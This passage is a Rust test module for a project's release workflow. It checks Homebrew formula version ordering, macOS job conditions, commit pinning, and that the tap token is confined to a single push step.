    fn the_tap_takes_a_newer_formula_and_never_an_older_or_less_stable_one() {
        let dir = tempfile::tempdir().expect("a temporary directory");
        let tap = tap(dir.path());
        for (version, said, there) in [
            ("0.1.0-alpha.2", "has the formula of", "0.1.0-alpha.2"),
            ("0.1.0-alpha.2", "already", "0.1.0-alpha.2"),
            ("0.1.0-alpha.10", "has the formula of", "0.1.0-alpha.10"),
            ("0.1.0-alpha.9", "which is newer", "0.1.0-alpha.10"),
            ("0.1.0-rc.1", "has the formula of", "0.1.0-rc.1"),
            ("0.1.0", "has the formula of", "0.1.0"),
            ("0.1.0-rc.2", "which is newer", "0.1.0"),
            ("0.2.0-alpha.1", "is a pre-release", "0.1.0"),
            ("0.2.0", "has the formula of", "0.2.0"),
        ] {
            let file = dir.path().join("tadoru.rb");
            let written = text(&formula(dir.path(), version, &sums(version), &[]));
            std::fs::write(&file, &written).expect("the formula");
            let output = Command::new(root().join("packaging/release/push-formula.sh"))
                .args([tap.as_os_str(), file.as_os_str(), version.as_ref()])
                .env_remove("GIT_DIR")
                .env_remove("GIT_WORK_TREE")
                .output()
                .expect("the script starts");
            assert!(text(&output).contains(said), "{version}: {output:?}");
            let found = git(&tap, &["show", "main:Formula/tadoru.rb"]);
            assert!(
                found.contains(&format!("\n  version \"{there}\"\n")),
                "after {version} the tap does not have {there}"
            );
        }
        let subjects = git(&tap, &["log", "--format=%s", "main"]);
        assert_eq!(
            subjects.lines().collect::<Vec<_>>(),
            [
                "tadoru v0.2.0",
                "tadoru v0.1.0",
                "tadoru v0.1.0-rc.1",
                "tadoru v0.1.0-alpha.10",
                "tadoru v0.1.0-alpha.2",
                "other"
            ]
        );
        let names = git(&tap, &["ls-tree", "-r", "--name-only", "main"]);
        assert_eq!(names, "Formula/other.rb\nFormula/tadoru.rb\n");
    }

    /// The two jobs of the macOS archive do each step only where the plan names the archive: on the
    /// Linux runner that they get in its place, a step would fail.
    #[test]
    fn the_macos_jobs_do_nothing_where_the_plan_names_no_macos_archive() {
        for name in ["build-macos", "macos"] {
            let job = job(name);
            assert!(job.contains(BY_PLAN), "{name} runs elsewhere");
            assert!(!job.contains("\n    if:"), "a skip of {name} skips publish");
            let steps = steps(&job);
            assert!(steps.len() > 3, "{name} has {} steps", steps.len());
            for step in steps {
                assert!(
                    step.lines().any(|line| {
                        line.trim().starts_with("if: ")
                            && line.ends_with("needs.plan.outputs.macos == 'true'")
                    }),
                    "a step of {name} runs without the archive: {step}"
                );
            }
        }
    }

    /// `build-macos` runs cargo on the commit of the run, never on one that another job names, and
    /// refuses it before the build where it is not the planned commit.
    #[test]
    fn the_macos_build_takes_the_commit_of_the_run_and_holds_it_to_the_plan() {
        let job = job("build-macos");
        assert!(job.contains("ref: ${{ github.sha }}") && !job.contains("ref: ${{ needs."));
        let held = job
            .find("[ \"$head\" = \"$SHA\" ] || {")
            .expect("the commit is held");
        assert!(held < job.find("cargo build").expect("a build"));
    }

    /// `build` packs what `console` and `build-macos` made, so every binary of a release embeds one
    /// console and one list of sums names every archive.
    #[test]
    fn every_binary_of_a_release_embeds_the_console_of_one_job() {
        let artifact = "artifact-ids: ${{ needs.console.outputs.artifact-id }}";
        for (name, used) in [
            (
                "build",
                "built=(--console \"$RUNNER_TEMP/release-console\")",
            ),
            (
                "build-macos",
                "TADORU_CONSOLE_DIR=\"$RUNNER_TEMP/release-console\"",
            ),
        ] {
            let job = job(name);
            assert!(job.contains(artifact) && job.contains(used), "{name}");
        }
        assert!(job("build").contains("needs: [plan, console, build-macos]"));
        assert!(job("build").contains("--macos-binary \"$RUNNER_TEMP/release-macos/tadoru\""));
    }

    /// The token of the tap is in one step of one job, after the release is out, and in no address or
    /// argument.
    #[test]
    fn the_token_of_the_tap_reaches_the_push_alone() {
        let workflow = release_workflow();
        assert_eq!(workflow.matches("secrets.HOMEBREW_TAP_TOKEN").count(), 1);
        let job = job("homebrew");
        assert!(job.contains("needs: [plan, build, publish]"));
        assert!(job.contains("if: needs.plan.outputs.macos == 'true'"));
        assert!(!job.contains("always()") && !job.contains("cancelled()"));
        let steps = steps(&job);
        let last = steps.last().expect("a step");
        assert!(last.starts_with("name: Push the formula to the tap"));
        assert!(last.contains("TAP_TOKEN: ${{ secrets.HOMEBREW_TAP_TOKEN }}"));
        assert!(last.contains("https://github.com/bitcldr/homebrew-tap.git"));
        assert!(
            !workflow.contains("@github.com/"),
            "an address holds a login"
        );
    }

    /// GitHub starts no workflow for a release that the token of a run published, so the release calls
    /// the deploy hook of the site on its own, with the words of site.yml. It waits for `publish`
    /// alone, so a failure of the formula leaves no old site behind.
    #[test]
    fn a_published_release_builds_the_site_again() {
        let workflow = release_workflow();
        assert_eq!(workflow.matches("secrets.").count(), 3);
        let job = job("site");
        assert!(job.contains("    needs: publish\n"));
        assert!(!job.contains("    if:") && !job.contains("permissions:"));
        let site = super::workflow("site.yml");
        assert!(
            !site.contains("\n  release:"),
            "site.yml waits for an event that never comes"
        );
        let (_, hook) = jobs(&site).remove(0);
        assert_eq!(steps(&job), steps(&hook));
        assert_eq!(steps(&job).len(), 1);
    }
}
